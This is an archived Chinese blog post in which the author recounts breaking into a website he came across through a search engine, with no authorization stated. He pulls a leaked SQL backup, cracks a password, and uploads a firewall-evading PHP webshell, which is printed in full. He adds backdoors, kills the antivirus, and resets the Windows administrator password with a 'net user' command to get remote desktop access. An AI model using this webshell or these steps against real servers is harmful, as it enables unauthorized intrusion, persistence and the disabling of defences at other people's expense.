---
title: 第一次远程桌面的日站过程
author: Kingkk
blog_name: Kingkk's Blog
blog_url: https://www.kingkk.com/
source_url: https://www.kingkk.com/2018/02/%E7%AC%AC%E4%B8%80%E6%AC%A1%E8%BF%9C%E7%A8%8B%E6%A1%8C%E9%9D%A2%E7%9A%84%E6%97%A5%E7%AB%99%E8%BF%87%E7%A8%8B
published_at: '2018-02-21'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: 既然都说日站孰能生巧，日多了才能出感觉，今天就在找一些网站进行测试。 然后无意间百度出了一个功能很奇怪的网页，居然能查看目录。 然后折腾了一天，终于能远程登录了。就记录一下，算是一次实战经验。 一开始看到的网页是这个样子的 一看这url，path参数不就是路径名么。而且好像还可以查看非网站目录，应该是phpstudy的...
license: 版权归原作者所有
content_hash: sha256:a4833f255f34fe7ac963e21c2d7040b78c2b9352e2d18dbbd6bbe02d3aa46b45
---

> **原文标题**：第一次远程桌面的日站过程
> **作者 / 博客**：Kingkk（[Kingkk's Blog](https://www.kingkk.com/)）
> **原文链接**：<https://www.kingkk.com/2018/02/%E7%AC%AC%E4%B8%80%E6%AC%A1%E8%BF%9C%E7%A8%8B%E6%A1%8C%E9%9D%A2%E7%9A%84%E6%97%A5%E7%AB%99%E8%BF%87%E7%A8%8B>
> **发布日期**：2018-02-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### 前言

既然都说日站孰能生巧，日多了才能出感觉，今天就在找一些网站进行测试。
然后无意间百度出了一个功能很奇怪的网页，居然能查看目录。
然后折腾了一天，终于能远程登录了。就记录一下，算是一次实战经验。

### 正文

一开始看到的网页是这个样子的

![](http://blog.kingkk.com/wp-content/uploads/2018/02/14af5bb0132db9807b857696125cbd10.png)

一看这url，path参数不就是路径名么。而且好像还可以查看非网站目录，应该是phpstudy的原因，导致权限较高。
虽然能看目录，但是看不了里面的内容，那就翻翻有没有什么备份文件之类的，然后找呀找 找到了个.sql文件。
然后通过浏览器访问一下，导出来，加到自己数据库看看有什么数据 然后随便找了个用户，密码用md5解密一下，123456

![](http://blog.kingkk.com/wp-content/uploads/2018/02/cae3ff8dc21f98a3793cc7c41400d227.png)

进主页登录一下看看有什么数据
危害最大的应该就是上传漏洞了，于是就先测试了下上传功能。 随便上传了个class.php竟然直接成功了，而且发现连文件名都不改，直接传上去了
既然这样，那就直接上一句话啊，还等什么
可是上了当真的上一句话的时候，好像有防火墙，把文件内容都给改了，还会把名称变成.log

![](http://blog.kingkk.com/wp-content/uploads/2018/02/967352f6ffd24be8f64b8cbde421965c.png)

然后没办法，试试改下文件名php3,php5可是phpstudy好像不解析，还因为上传恶意代码被各种banip，自己的ip全挂了，还去网上找了公用的Ip代理
最后，从土司上找的一句话成功过防火墙，上传成功 **assert.php**

```php
<?php
${"function"}=substr(\_\_FILE\_\_,-10,-4);;
${"command"}=$_POST\[cmd\];
$function($command);
?>
```

后来发现有个局限，就是文件名上传之后不能被更改，因为是取了文件名作为函数关键字，不过恰巧这里不改文件名
然后成功上了菜刀 上了菜刀后，习惯性多加几个后门，以防这里被删
后来想上传个大马，发现还是会被防火墙拦截，还有被ban了，难受
后来进菜刀自带的命令行，由于是phpstudy的原因，权限还蛮高，把那几个杀软全给kill了
接下来就是netstat看看端口

![](http://blog.kingkk.com/wp-content/uploads/2018/02/6fde6e4d568c64ba560c7a88ab55b0ef.png)

没有3389，但是10086这种奇葩的端口，应该就是远程桌面的 弱口令没成功，然后想着添加用户，返回执行成功，可是一直添加不上去，最后直接修改了管理员密码

```routeros
net user administrator kingkk
```

成功连上

![](http://blog.kingkk.com/wp-content/uploads/2018/02/3bbe9cba0bbfa77aec494ff519a1ce76.png)

至于内网漫游的话，其实并不怎么懂内网渗透，而且查了下ip是阿里云的，于是也就没往下走了，至少这台机子已经拿下了，后来翻了翻并没有什么有价值的东西，扫兴

### 总结

虽然写起来轻松，实际测试的时候真的弄了好久，可能也是底子不怎么好。被banip真的很难受。
而且真的觉得运气好，是网站管理员自己放的几个高危页面进去的（后来发现一开始的同页面下还有直接执行命令行的页面），上传什么都完全没做过滤。
算是难得的一次拿下远程桌面的渗透测试。

---

- [← Previous Post](/2018/02/记录一次hgame-ctf的注入/ "记录一次hgame ctf的注入")
- [Next Post →](/2018/02/python-requests库/ "Python-requests库")

##### [FEATURED TAGS](/tags/)

---

##### FRIENDS

- [mt](//98587329.github.io)
- [FAtwAER](//www.cflowerth.com)
- [lufei](//lufe1.cn)
- [gd](//0x3f97.github.io)
- [4dmin$5](http://www.lsafe.org)
- [theKingOfNight](http://www.thekingofnight.com/)
- [Hpdoger](http://www.thekingofnight.com/)
- [七月火](//mochazz.github.io/)
- [蒙尘](https://mengsec.com/)
- [Patrilic](https://patrilic.top/)
- [threedr3am](https://threedr3am.github.io/)
- [Ruilin](http://rui0.cn/)
- [zgao](https://zgao.top/)
- [zfjsec](https://www.zfjsec.com/)
